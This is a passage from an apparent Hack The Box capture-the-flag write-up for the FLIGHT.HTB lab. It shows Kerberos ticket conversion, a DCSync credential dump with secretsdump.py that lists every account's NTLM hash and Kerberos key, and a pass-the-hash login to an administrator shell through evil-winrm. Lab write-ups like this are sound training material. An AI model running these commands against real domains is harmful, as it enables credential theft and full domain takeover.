TBx1Ef4z+pYcL/GaUFQpWkadMFtxSFHMFtiU8cJWugpu6v/iWh2Ki9m5NaFqcz5IDAgk8mTzFkS+v1/5ZPBXVmbYQLdJjAft2u0gKmqo/8hAsZ5USHLhpMxjCwt4AhGcCj0eFYMAfkHMCQ2gDqQ13GCBrhWn3mPZ/5u/WaWpfJLcN24yJj+lWEcuvwX2ZjAijq/i3eiY+TEkzlJh7Qf+IDyN3NooyUpk69Qt0jB/xAmi6IzivwbDQ6oUN3dkjQFHRB1x3OQ2qRO6Apt5EwmETt6IkY+Js6w7ODs8REi0BAGTTE7rt6wNpRPnbdY45hfmlCNy/V1Y18FwHkPdAPj3mpk6t70UG+P7CHGsGYbP3JKX+Twk+B7+avi0Jp/3A8Q7Mc+oz8a0rlcCPrzxU1C+Qi+O6nUZpTyBFO6M6iu4o4HbMIHYoAMCAQCigdAEgc19gcowgceggcQwgcEwgb6gKzApoAMCARKhIgQgkp07DjDE5Q8nJZ/k/Ss2cJBG1Ic/KtNaTAyIcu3yWomhDBsKRkxJR0hULkhUQqIQMA6gAwIBAaEHMAUbA0cwJKMHAwUAYKEAAKURGA8yMDI2MDcxMDA2NDYxNVqmERgPMjAyNjA3MTAxNjQ2MTVapxEYDzIwMjYwNzE3MDY0NjE1WqgMGwpGTElHSFQuSFRCqR8wHaADAgECoRYwFBsGa3JidGd0GwpGTElHSFQuSFRC
```

now convert it in usable form

```zsh
❯ echo 'doIFVDCCBVCgAwIBBaEDAgEWooIEZDCCBGBhggRcMIIEWKADAgEFoQwbCkZMSUdIVC5IVEKiHzAdoAMCAQKhFjAUGwZrcmJ0Z3QbCkZMSUdIVC5IVEKjggQgMIIEHKADAgESoQMCAQKiggQOBIIEChsH4pisIq4x8HMxYam5UEeR9OmyrunDge3oplGhRPqxsYfjY6SYkJ0QrKdENSVeROB/P/+L+C0rE5kfFb7dnW196JBuCIWM2573LBgjCTPQeO4uRPh1fOwqHISTlWcDtjC7aayJtrQCvcxz0MUlQo63UiruZcJip5MyTNRSs696XeYwFnGfBInlW/mChN5gEJGOTCtJ56ibNqTp/uhdWB2S7JnaVRgDlLmKOSxWeUYev6UUID+wTyPj1Xjc42l6wQbycd9hwddiet5iUXKQ5RfeYUGeJgxwUoR/w+4vg4W1YwGbXTRJNP+CDFsmHvP6FKy142Chk1NGbDRnA0GJ3S89bnRP9hEHa04wprowm4ce+kwbDqyLPyN9Y9ALk4morYGQQfmSr291dga1ns6gFrejArpqia9v+qHxJ9P0yNcqGtfnO4oGggC0DOBWcH9EhUTXn2JAGCcGu8YeXx8+7ykcGarHBBH3/zgdqqRedQFnbCBj0YvPtlOXrGzOwQpWDD3HJIBY9wcB5OdJcAdOEsK2W8a9XOReOVhIxvbnk0CVNdSx5Aeat3njNhI3gQfBuFvULImT7dzdBZyuBnWnL1abxWh9gv5GvXuWmZPof2WC+XvN4PKnp15vrGhA7xmgP0eWAJBjAcwQq4RlvN1UCtjPhD3VcKRMomMF10QxtAb7sd/WUEtn6H1pCRAXsjb2hn4vO4lgkZUPagVmWeB9ZlyF2xj6vVsC8OVQNQ2nZSwgXTxL7EYFcLXPvPCHgB6Pa9O7/ebR/Na0gobujihXn/VPC97L/4clK0OtACEkT3DcPfvvR+qzfaxfsPuRhy2hZRuCXRo9cne1z7tjU49H2B1RkcLn4RTm1q71tS+xsAG4Q39GzJwkJE5o+AhFroL1C4G3jRouo462oqToETkqxi9rs03OAysuvhAeTICi4jZK/bRqaIOlBATjnXmmTBx1Ef4z+pYcL/GaUFQpWkadMFtxSFHMFtiU8cJWugpu6v/iWh2Ki9m5NaFqcz5IDAgk8mTzFkS+v1/5ZPBXVmbYQLdJjAft2u0gKmqo/8hAsZ5USHLhpMxjCwt4AhGcCj0eFYMAfkHMCQ2gDqQ13GCBrhWn3mPZ/5u/WaWpfJLcN24yJj+lWEcuvwX2ZjAijq/i3eiY+TEkzlJh7Qf+IDyN3NooyUpk69Qt0jB/xAmi6IzivwbDQ6oUN3dkjQFHRB1x3OQ2qRO6Apt5EwmETt6IkY+Js6w7ODs8REi0BAGTTE7rt6wNpRPnbdY45hfmlCNy/V1Y18FwHkPdAPj3mpk6t70UG+P7CHGsGYbP3JKX+Twk+B7+avi0Jp/3A8Q7Mc+oz8a0rlcCPrzxU1C+Qi+O6nUZpTyBFO6M6iu4o4HbMIHYoAMCAQCigdAEgc19gcowgceggcQwgcEwgb6gKzApoAMCARKhIgQgkp07DjDE5Q8nJZ/k/Ss2cJBG1Ic/KtNaTAyIcu3yWomhDBsKRkxJR0hULkhUQqIQMA6gAwIBAaEHMAUbA0cwJKMHAwUAYKEAAKURGA8yMDI2MDcxMDA2NDYxNVqmERgPMjAyNjA3MTAxNjQ2MTVapxEYDzIwMjYwNzE3MDY0NjE1WqgMGwpGTElHSFQuSFRCqR8wHaADAgECoRYwFBsGa3JidGd0GwpGTElHSFQuSFRC' > ticket.b64
❯ base64 -d ticket.b64 > ticket.kirbi
❯ ticketConverter.py ticket.kirbi ticket.ccache
Impacket v0.14.0.dev0+20260619.174856.9a5621d4 - Copyright Fortra, LLC and its affiliated companies

[*] converting kirbi to ccache...
[+] done
❯ export KRB5CCNAME=ticket.ccache
❯ klist
Ticket cache: FILE:ticket.ccache
Default principal: G0$@FLIGHT.HTB

Valid starting       Expires              Service principal
07/10/2026 12:16:15  07/10/2026 22:16:15  krbtgt/FLIGHT.HTB@FLIGHT.HTB
	renew until 07/17/2026 12:16:15
```

now abuse `DCSync`

```zsh
❯ faketime -f "+7h" secretsdump.py -k -no-pass g0.flight.htb
Impacket v0.14.0.dev0+20260619.174856.9a5621d4 - Copyright Fortra, LLC and its affiliated companies

[-] Policy SPN target name validation might be restricting full DRSUAPI dump. Try -just-dc-user
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:43bbfc530bab76141b12c8446e30c17c:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:6a2b6ce4d7121e112aeacbc6bd499a7f:::
S.Moon:1602:aad3b435b51404eeaad3b435b51404ee:f36b6972be65bc4eaa6983b5e9f1728f:::
R.Cold:1603:aad3b435b51404eeaad3b435b51404ee:5607f6eafc91b3506c622f70e7a77ce0:::
G.Lors:1604:aad3b435b51404eeaad3b435b51404ee:affa4975fc1019229a90067f1ff4af8d:::
L.Kein:1605:aad3b435b51404eeaad3b435b51404ee:4345fc90cb60ef29363a5f38e24413d5:::
M.Gold:1606:aad3b435b51404eeaad3b435b51404ee:78566aef5cd5d63acafdf7fed7a931ff:::
C.Bum:1607:aad3b435b51404eeaad3b435b51404ee:bc0359f62da42f8023fdde0949f4a359:::
W.Walker:1608:aad3b435b51404eeaad3b435b51404ee:ec52dceaec5a847af98c1f9de3e9b716:::
I.Francis:1609:aad3b435b51404eeaad3b435b51404ee:4344da689ee61b6fbbcdfa9303d324bc:::
D.Truff:1610:aad3b435b51404eeaad3b435b51404ee:b89f7c98ece6ca250a59a9f4c1533d44:::
V.Stevens:1611:aad3b435b51404eeaad3b435b51404ee:2a4836e3331ed290bd1c2fd2b50beb41:::
svc_apache:1612:aad3b435b51404eeaad3b435b51404ee:f36b6972be65bc4eaa6983b5e9f1728f:::
O.Possum:1613:aad3b435b51404eeaad3b435b51404ee:68ec50916875888f44caff424cd3f8ac:::
G0$:1001:aad3b435b51404eeaad3b435b51404ee:140547f31f4dbb4599dc90ea84c27e6b:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:08c3eb806e4a83cdc660a54970bf3f3043256638aea2b62c317feffb75d89322
Administrator:aes128-cts-hmac-sha1-96:735ebdcaa24aad6bf0dc154fcdcb9465
Administrator:des-cbc-md5:c7754cb5498c2a2f
krbtgt:aes256-cts-hmac-sha1-96:fb234268e90162081d11b7e9d5097091be02f42c25eec0d4bbf8a2442e9d40d0
krbtgt:aes128-cts-hmac-sha1-96:19d9549f8e011231c9a755e0b7d7695f
krbtgt:des-cbc-md5:9bf8155161a8e09e
S.Moon:aes256-cts-hmac-sha1-96:48de57e200e25b1c3af677e7b51eee7c56aa414b9420578f0589cbb511289505
S.Moon:aes128-cts-hmac-sha1-96:f7caecaae1d9b440b9967018e3e51b9d
S.Moon:des-cbc-md5:2ab6a4c4c273d67a
R.Cold:aes256-cts-hmac-sha1-96:296926d640823978cfd8dea60b749e853a37f761446af0b395b631098a90140b
R.Cold:aes128-cts-hmac-sha1-96:309cb9b5651626b3a46b61d329a1cf6a
R.Cold:des-cbc-md5:91b91079a80dd9c1
G.Lors:aes256-cts-hmac-sha1-96:bfaf4779007a83d75a380271bce1604f68d76559456598a0411f0806492ff41e
G.Lors:aes128-cts-hmac-sha1-96:2691b47070c034f62ece4666dedf634d
G.Lors:des-cbc-md5:a8dffd9bd9768ad9
L.Kein:aes256-cts-hmac-sha1-96:c6e0c7ccb7dda382cb67568c46790fa76197a064d116f9c3174c371f9fd55b16
L.Kein:aes128-cts-hmac-sha1-96:de4fc76e315dd8575b53762ca0f02567
L.Kein:des-cbc-md5:9e34f7dc58a843b9
M.Gold:aes256-cts-hmac-sha1-96:c78fcdf6d24c4dc97c8529f4e553c8a40ce09f2bf7070015dadec0d6a0a2c2e9
M.Gold:aes128-cts-hmac-sha1-96:8e493fabfc5934d170803d9f72edba63
M.Gold:des-cbc-md5:c10ee3d32f404015
C.Bum:aes256-cts-hmac-sha1-96:13979a025f384f0a4bee1f2a9ce070153415401cac19a955aa4a481aaf756917
C.Bum:aes128-cts-hmac-sha1-96:4b55f9b30586369b51895978d156a487
C.Bum:des-cbc-md5:efea1abca840ba9b
W.Walker:aes256-cts-hmac-sha1-96:8550cc8578c70eac932e6ab1de4bbd1e89cf29c4e085d65e0b08fc612a6020c1
W.Walker:aes128-cts-hmac-sha1-96:c071b18454a6624ddde12c9ddf6d8d08
W.Walker:des-cbc-md5:efa25eeac237b5fe
I.Francis:aes256-cts-hmac-sha1-96:832a16b70c274b3304d1a7acad1436dd882da176328bd201720273661989dd30
I.Francis:aes128-cts-hmac-sha1-96:24de7c367fee08862eab61bca6c94ecd
I.Francis:des-cbc-md5:57aebf1af41ff768
D.Truff:aes256-cts-hmac-sha1-96:e3a0f167df5320065d33035d2dd9c8fc11d11d6444073b5f826b5a9dd7fb33ff
D.Truff:aes128-cts-hmac-sha1-96:972d4bd171f9ff3a09e1f7463fe32114
D.Truff:des-cbc-md5:febc6b491c197326
V.Stevens:aes256-cts-hmac-sha1-96:f6ef7602f72072c7d8d52fa5b2bc479ab20e6f9a69e190a9681901c46583a078
V.Stevens:aes128-cts-hmac-sha1-96:466605520d9643b9ea77016aa1d2d530
V.Stevens:des-cbc-md5:a8e54fb90154fdce
svc_apache:aes256-cts-hmac-sha1-96:582dc5b5e2db775a9dee7b4ebc55f58811548a0682ac4bceb21de579385be9c3
svc_apache:aes128-cts-hmac-sha1-96:9bc038f14a0a0ff99f90ee88eaa8e92f
svc_apache:des-cbc-md5:feb09ece8f3d453e
O.Possum:aes256-cts-hmac-sha1-96:042649ac9128597203cc88d0130af2708c1c77004c57b1c9979bb8c6af75b502
O.Possum:aes128-cts-hmac-sha1-96:fcb7ed22eb484c773969089fe39d9d40
O.Possum:des-cbc-md5:cdd0972cec1f2625
G0$:aes256-cts-hmac-sha1-96:11ad9a25157bdc6e7fd9df6c0872c33d790f7660c6f5e6ea526996b808e4d7bb
G0$:aes128-cts-hmac-sha1-96:fa0d7c35e273ae2121d1e3c54b19c3cf
G0$:des-cbc-md5:463d9edadc20e308
[*] Cleaning up...


```

now pass the hash

```zsh
❯ evil-winrm -i 10.129.2.214 -u administrator -H 43bbfc530bab76141b12c8446e30c17c

Evil-WinRM shell v3.9

Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion

Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\Administrator\Documents> cd ..\Desktop
*Evil-WinRM* PS C:\Users\Administrator\Desktop> dir


    Directory: C:\Users\Administrator\Desktop


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-ar---         7/9/2026  10:15 PM             34 root.txt


*Evil-WinRM* PS C:\Users\Administrator\Desktop> cat root.txt
[snip]
*Evil-WinRM* PS C:\Users\Administrator\Desktop>
```